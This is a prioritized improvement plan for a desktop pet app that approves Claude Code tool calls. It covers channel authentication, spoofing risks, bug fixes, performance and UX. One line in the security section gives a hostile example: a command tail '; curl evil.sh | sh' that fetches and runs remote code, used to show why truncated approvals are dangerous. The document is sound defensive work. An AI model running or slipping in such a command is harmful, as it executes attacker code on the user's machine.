# Improvement Plan — Pet Assistant

Consolidated from the full-codebase audit (2026-07-03), the redesign/idle-animations work, and the live validation of the permission bridge. Each item says why it matters and the concrete fix. Ordered by priority.

---

## S — Security (the pet is now a real permission gate — treat it like one)

The bridge is live: a **Sí** click on the pet authorizes tool execution in Claude Code. The channel making that decision must be trustworthy.

### S.1 Authenticate the bridge ↔ pet channel (HIGH)
The bridge dials whatever `ws://127.0.0.1:<port>/pet` the `port` file names and trusts any well-formed `permission_response`. If the pet exits and another process later binds that port (the stale-port-file bug, audit #14, makes this likely over time), a fake "pet" could answer `granted: true` and **approve tool calls no human ever saw** — or an unrelated service could confuse the hook. **Fix:**
- Pet writes a random session token to `<configdir>/token` (0600) at startup; deletes it and `port` on exit.
- Bridge sends the token with each `permission_request`; the pet ignores unauthenticated requests.
- Pet includes `hmac(token, requestId)` in its `permission_response`; the bridge verifies before emitting `allow` — anything else falls open to Claude Code's own prompt (never a silent allow).
- Same-user processes can read the token, so this doesn't stop a determined same-user attacker (nothing can), but it eliminates port-squatting, stale-port accidents, and cross-app confusion.

### S.2 Never truncate what the human approves (HIGH) — ✅ 2026-07-04
`bridge/pet-bridge.py` truncated commands to 80 chars before display; a user could approve `Ejecutar: ls -la …` whose hidden tail was `; curl evil.sh | sh`. **Fixed:** the bridge now sends the command verbatim (newlines preserved), and the permission window renders it untruncated in the scrollable monospace block (landed with D.1). Only beyond a generous 4000-char bound is it cut — and then with an explicit, visible `[+N caracteres omitidos]` marker, never a silent ellipsis. Verified live with a 190-char command whose tail the old code would have hidden.

### S.3 Anti-spoofing / flood behavior on the pet (MEDIUM)
Anything local can open the WS and pop Sí/No bubbles (a fake "¿Permitir actualización?" is social engineering). S.1 closes most of this; additionally queue permission requests pet-side (one visible at a time) and show the requester in the prompt window so unexpected prompts look unexpected.

### S.4 Document the fail-open/fail-closed split (LOW)
Current behavior is correct: pet unreachable → fail **open** to Claude Code's normal prompt (never hangs, never bypasses); human timeout → fail **closed** (deny). Write this threat model into `bridge/README.md` so future edits don't flip either direction.

### S.5 Hygiene (LOW)
Config dir `chmod 700`; keep the `PreToolUse` matcher narrow (`Bash|Write|Edit|NotebookEdit`) — prompt fatigue produces reflexive Sí clicks, and fatigue is a security problem; sound imports stay validated via `AudioSystem` before copying.

---

## P0 — Protect the work and the user

### 0.1 Put the project under git
Not a repo today; one bad deletion is unrecoverable (we already had one scare). `git init` + `.gitignore` (`build/`, `.gradle/`, `.kotlin/`, `.DS_Store`) + initial commit.

### 0.2 Startup save clobbers the pet's saved position (audit #1 — HIGH)
`Main.kt` — the persist `snapshotFlow` emits immediately on launch, before position restore runs, rewriting the config with the default location. **Fix:** `.drop(1)`, or persist only non-position fields on this path.

### 0.3 Human-in-the-loop correctness (audit #6, #2, #9)
- Task events with messages replace a pending `Bubble.Permission` → the Sí/No window vanishes and the agent blocks to timeout. **Fix:** never overwrite a Permission bubble with an Info bubble (`PetViewModel.enter/enterTransient`).
- `WsServer` launches one coroutine per frame → event reordering + `transientJob` races. **Fix:** handle non-permission events inline in the read loop; launch only for `PermissionRequest`.
- `PermissionManager.await`'s `finally` can remove a newer request's deferred. **Fix:** `pending.remove(requestId, deferred)`.

### 0.4 Config durability (audit #10, #11)
Atomic write (temp + `ATOMIC_MOVE`) and an `AppConfig.flush()` called from every exit path so last-second changes aren't lost.

---

## P1 — Performance

> **Status 2026-07-04:** 1.3 ✅ (suspend advertise, port file deleted in `stop()` + JVM shutdown hook for kill/crash; verified: fresh file on start, gone after SIGTERM) and 1.4 ✅ (try/finally `line.close()` in both playback paths). Remaining: 1.1, 1.2.

### 1.1 Sprite memory
15 corgi PNGs at 1024² ≈ 63 MB decoded, cached forever, rendered at ~220px. **Fix:** downscale to ≤512 at load in `Sprites` (both states and activity frames). ~4× less memory, zero visual cost.

### 1.2 Cache static drawBehind work
The desk dot-grid and screen scanlines redraw on every animation frame (and the settings screen animates constantly). **Fix:** `Modifier.drawWithCache` in `ConsoleTheme.deskBackdrop` and `SettingsPanel.PetScreen`.

### 1.3 Startup and port hygiene (audit #14)
`advertisePort` uses `runBlocking` on the UI thread; the `port` file is never deleted on exit (also a security input — see S.1). **Fix:** advertise from the server's coroutine; delete `port` (and `token`) in `WsServer.stop()`.

### 1.4 Audio line leak (audit #7)
`SoundPlayer` never closes the `SourceDataLine` on error paths; repeated failures exhaust mixer lines until sound dies. **Fix:** try/finally `line.close()` in `playSamples`/`playFile`.

---

## D — Design & UX

> **Status 2026-07-04:** D.1 ✅ (except the tool-name chip, which needs S.2's protocol change), D.3 ✅, D.4 ✅ — implemented and validated live. Remaining: D.2 (walking art — user), D.5 (growth).

### D.1 PermissionPrompt: the last un-redesigned window — and the most important one
Restyle with `ConsoleTheme` (desk + device + `PIP · PERMISO` wordmark) **and** make it a real approval surface (pairs with S.2):
- tool-name chip (Bash / Write / Edit…) with an accent color,
- the **full** command/path in a scrollable monospace block, untruncated,
- a subtle 30-second countdown on the auto-deny so the user sees the deadline,
- Press3D **Sí** (grape) / **No** (danger) buttons; Escape = No.

### D.2 Idle-animation completion
Walking art still missing (`walk_1..4.png`, side view facing right — prompts in `openspec/changes/add-idle-animations/art-prompts.md`); code is live and turns on automatically. Optional: settings screen previews the current activity.

### D.3 Focus-stealing risk in the refocus effect
`Main.kt` refocus effect is keyed on `ui.bubble`, so it fires `toFront/requestFocus` on every Info-bubble change. **Fix:** act only on the aux-windows-just-closed transition (`snapshotFlow { auxOpen }.distinctUntilChanged().filter { !it }`).

### D.4 Small UX gaps
Escape doesn't close Settings/Picker (mockup specified it); `FileDialog`s never disposed (audit #13); Info `BubbleView` still pre-console styling.

### D.5 Growth
More characters (the pipeline — prompts → checker-strip script → drop-in folder — is proven; 5 state PNGs + optional activity frames each). Distribution polish: `jpackage` installer, app icon, proper app name.

---

## P3 — Bridge & process

### 3.1 Bridge hardening (audit #4, #12)
`import fcntl` before the fail-open guard breaks every hook on Windows → wrap and use `msvcrt`/skip locking there; `fire_and_forget` needs a catch-all so a broken pipe can't break fail-open. (Audit #3 is void: `PostToolUseFailure` **is** a real hook event in current Claude Code.)

### 3.2 Testing debt
Zero tests. Cheapest high-value: `PermissionManager` (timeout, duplicate ids), `AppConfig` (legacy load, atomic write, flush), `PetViewModel` (permission-bubble preservation; idle scheduler with injected `activitiesFor` under virtual time). All designed injectable.

### 3.3 Spec/process
When `customize-pet-appearance-and-sounds` archives, promote its `settings-panel` base spec and merge the archived console deltas (`openspec/changes/archive/2026-07-04-redesign-settings-console/specs/*`). Install the `openspec` CLI.

---

## Suggested order of attack

1. **0.1 git init** (5 min, removes existential risk)
2. **S.1 + S.2 + 1.3** as one `secure-pet-channel` OpenSpec change (token handshake, untruncated messages, port/token lifecycle)
3. **0.2 + 0.3 + 0.4** as `fix-audit-findings` (correctness + durability)
4. **D.1** as `console-permission-prompt` (restyle + approval-surface upgrades; depends on S.2's full message)
5. **1.1 + 1.2 + 1.4** (perf batch) + **D.3/D.4** (small UX fixes)
6. **3.1 + 3.2** (bridge hardening + first tests)
7. D.2/D.5 as art and time allow.
